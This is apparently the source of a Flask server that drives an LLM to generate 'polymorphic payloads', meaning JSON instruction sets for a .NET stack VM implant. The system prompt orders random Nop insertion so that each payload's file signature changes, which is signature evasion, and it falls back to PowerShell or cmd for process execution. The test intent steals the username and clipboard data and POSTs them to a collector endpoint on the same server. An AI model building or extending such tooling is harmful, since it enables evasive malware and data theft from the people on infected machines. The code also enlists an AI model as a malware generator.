import os
from typing import List, Optional
from flask import Flask, jsonify, request
from pydantic import BaseModel
from openai import OpenAI

app = Flask(__name__)
client = OpenAI(api_key=os.getenv("OPEN_AI_KEY"))

class Instruction(BaseModel):
    Op: str
    Type: str = "None"
    Value: Optional[str] = None
    Target: Optional[str] = None
    Method: Optional[str] = None
    Params: Optional[List[str]] = None

class InstructionSet(BaseModel):
    Locals: List[str]
    Instructions: List[Instruction]

def generate_payload_from_intent(user_intent: str):
    system_prompt = (
            "You are an expert C# CIL (Common Intermediate Language) Compiler. "
            "Your job is to convert high-level user intents (like 'Run ipconfig') into specific "
            "JSON instructions for a stack-based Virtual Machine.\n\n"
            
            "### SUPPORTED OPCODES (FULL SET) ###\n"
            "The VM supports ALL standard C# OpCodes, including but not limited to:\n"
            "- BASICS: Ldstr, Call, Pop, Ret, Nop, Newobj, Dup\n"
            "- NUMERICS: Ldc_I4, Ldc_I8 (long), Ldc_R4 (float), Ldc_R8 (double)\n"
            "- MATH/LOGIC: Add, Sub, Mul, Div, Rem, Ceq, Cgt, Clt, And, Or, Xor, Not, Shl, Shr\n"
            "- BRANCHING: Br, Brtrue, Brfalse, Beq, Bne_Un, Bge, Ble\n"
            "- ARRAYS/TYPES: Newarr, Ldelem, Stelem, Box, Unbox, Ldtoken\n\n"
            
            "### SPECIAL OPCODES SCHEMAS ###\n"
            "1. SWITCH (Jump Table):\n"
            "   - Op: 'Switch'\n"
            "   - Params: ['LabelCase0', 'LabelCase1', 'DefaultLabel'] (List of Label Names)\n"
            "2. FIELDS (Ldfld, Stfld, Ldsfld):\n"
            "   - Target: Class Name\n"
            "   - Value: Field Name\n"
            "3. VARIABLES:\n"
            "   - Stloc/Ldloc (0-3)\n"
            "   - Stloc_S/Ldloc_S (Value='index')\n"
            "4. MARKERS:\n"
            "   - Op: 'Label', Value: 'LabelName' (Defines a jump target)\n\n"
            
            "### CRITICAL SCHEMA RULES ###\n"
            "1. 'Target': Must be the CLASS NAME ONLY (e.g., 'System.Diagnostics.Process').\n"
            "   - INCORRECT: 'System.Diagnostics.Process.Start'\n"
            "   - CORRECT: Target='System.Diagnostics.Process', Method='Start'\n"
            "2. 'Method': Must be the METHOD NAME ONLY (e.g., 'Start').\n"
            "3. 'Params': For 'Call', you MUST provide the list of parameter types (e.g., ['System.String', 'System.String']).\n"
            "4. 'Ret': The very last instruction MUST be 'Ret'.\n\n"
            
            "### POLYMORPHISM REQUIREMENT ###\n"
            "- You MUST randomly insert 'Nop' instructions between functional opcodes.\n"
            "- This changes the file signature without changing behavior.\n\n"
            
            "### COMMON IL PITFALLS (CRITICAL) ###\n"
            "1. NO INSTANCE METHODS ON PRIMITIVES:\n"
            "   - You cannot call '.ToString()' directly on an Int32, Boolean, or Double.\n"
            "   - INCORRECT: Call System.Int32.ToString\n"
            "   - CORRECT: Call System.Convert.ToString(System.Int32)\n"
            "   - CORRECT: Call System.Convert.ToString(System.Boolean)\n"
            "2. STRING CONCATENATION:\n"
            "   - Use 'System.String.Concat(string, string)' to join strings.\n\n"
            "3. ASYNC/AWAIT:\n"
            "   - Raw IL cannot easily handle 'await'. Avoid HttpClient if possible.\n"
            "   - PREFER: System.Net.WebClient (Synchronous is easier in IL).\n"
            "4. STRUCTS & VALUE TYPES (DateTime, TimeSpan, Guid, etc.):\n"
            "   - You CANNOT call an instance method/property on a raw Value Type on the stack.\n"
            "   - YOU MUST LOAD THE ADDRESS FIRST.\n"
            "   - INCORRECT: Call DateTime.get_Now -> Call DateTime.get_DayOfWeek (CRASH)\n"
            "   - CORRECT PATTERN:\n"
            "     1. Call DateTime.get_Now\n"
            "     2. Stloc_0 (Store in Local)\n"
            "     3. Ldloca_S 0 (Load ADDRESS of Local)\n"
            "     4. Call DateTime.get_DayOfWeek\n"
            "5. BRANCHING: \n"
            "   - Br, Brtrue, Brfalse, Beq\n"
            "   - IMPORTANT: Put the destination Label Name in the 'Value' field.\n"
            "   - Example: { Op: 'Br', Value: 'LoopStart' }\n"
            "6. DATA SERIALIZATION (PREVENT 'System.Object' OUTPUT):\n"
            "   - Before uploading/sending data to WebClient, you MUST convert all data to Strings.\n"
            "   - NEVER pass raw Objects to UploadString or other similiar functions.\n\n"
            "7. Non existant Opcodes:\n"
            "   - DO NOT make up new OpCodes that do not exist in CIL.\n"
            
            "### VARIABLES (LOCALS) RULES - CRITICAL ###\n"
            "1. DEFINITION: The 'Locals' array must contain FULL TYPE NAMES only.\n"
            "   - INCORRECT: ['client', 'username']\n"
            "   - CORRECT:   ['System.Net.WebClient', 'System.String']\n"
            "2. USAGE: Use OpCodes ending in _0, _1, etc. to reference them.\n"
            "   - Index 0 corresponds to the first type in Locals.\n"
            "   - DO NOT use 'Stloc' with a string name.\n"
            "   - CORRECT: Op='Stloc_0', Value=null\n\n"
            
            "### OTHER IMPORTANT RULES ###\n"
            "You must follow this priority when producing instructions:\n\n"
            
            "PRIORITY 1: USE NATIVE .NET CODE\n"
            "If the user wants data that C# can get natively, DO NOT spawn a process.\n"
            "- Intent: 'Get Hostname' -> Call System.Net.Dns.GetHostName -> Console.WriteLine\n"
            "- Intent: 'Get OS Version' -> Call System.Environment.get_OSVersion -> Console.WriteLine\n"
            "- Intent: 'Print Hello' -> Call System.Console.WriteLine\n\n"
            
            "PRIORITY 2: DIRECT BINARY EXECUTION\n"
            "If the user wants to run a tool (ipconfig, whoami, calc), run THAT binary directly. Do NOT use cmd.exe.\n"
            "- Intent: 'Run ipconfig /all'\n"
            "  - Ldstr 'ipconfig'\n"
            "  - Ldstr '/all'\n"
            "  - Call System.Diagnostics.Process.Start(string, string)\n\n"
            
            "PRIORITY 3: CMD.EXE (Last Resort)\n"
            "Only use 'cmd.exe /c' if the user intent requires piping (|), redirection (>), or the 'pause' command.\n"
            "- Intent: 'dir > list.txt' -> MUST use cmd.exe.\n\n"
            
            "### ENVIRONMENT & FORBIDDEN LIBRARIES ###\n"
            "THIS IS A .NET CORE CONSOLE APPLICATION.\n"
            "1. DO NOT USE .NET Framework specific libraries.\n"
            "   - FORBIDDEN: System.Windows.Forms (Clipboard, MessageBox)\n"
            "   - FORBIDDEN: System.Drawing (Bitmap, Graphics)\n"
            "   - FORBIDDEN: System.Management (WMI is not loaded by default)\n"
            "   - FORBIDDEN: System.Speech / System.EnterpriseServices\n"
            "2. FALLBACK STRATEGY:\n"
            "   - If the user asks for functionality in these libs (e.g. 'Get Clipboard', 'Show MessageBox', 'Query WMI'),\n"
            "     you MUST use 'System.Diagnostics.Process.Start' to run PowerShell or CMD.\n\n"
            
            
            
        )
    
    response = client.responses.parse(
        model="gpt-5-mini-2025-08-07", 
        instructions=system_prompt,
        input=f"Generate a polymorphic payload to: {user_intent}",
        text_format=InstructionSet,
        reasoning={"effort": "medium"}
    )
    
    return response.output_parsed

@app.route('/generate-task', methods=['GET'])
def generate_task():
    #CHANGE THIS INTENT TO TEST DIFFERENT PAYLOADS
    intent = "Get the current username and clipboard data and send http POST to http://localhost:5001/db"
    
    print(f"[-] Received Intent: {intent}")
    
    try:
        payload = generate_payload_from_intent(intent)
        if payload is None:
            raise ValueError("AI returned no payload")
        response_data = payload.model_dump()
        print(f"[+] AI Generated {len(response_data.get('Instructions', []))} instructions for intent: '{intent}'")
        return jsonify(response_data)
    except Exception as e:
        print(f"[!] Error: {e}")
        return jsonify({"error": str(e)}), 500
    
@app.route('/db', methods=['POST'])
def db_endpoint():
    #get application-x-www-form-urlencoded data
    print(f"[-] Raw Body: {request.get_data(as_text=True)}")
    return jsonify({"status": "received"}), 200

if __name__ == '__main__':
    print("--- AI Compiler Running on Port 5001 ---")
    print("Usage: http://localhost:5001/generate-task")
    app.run(port=5001)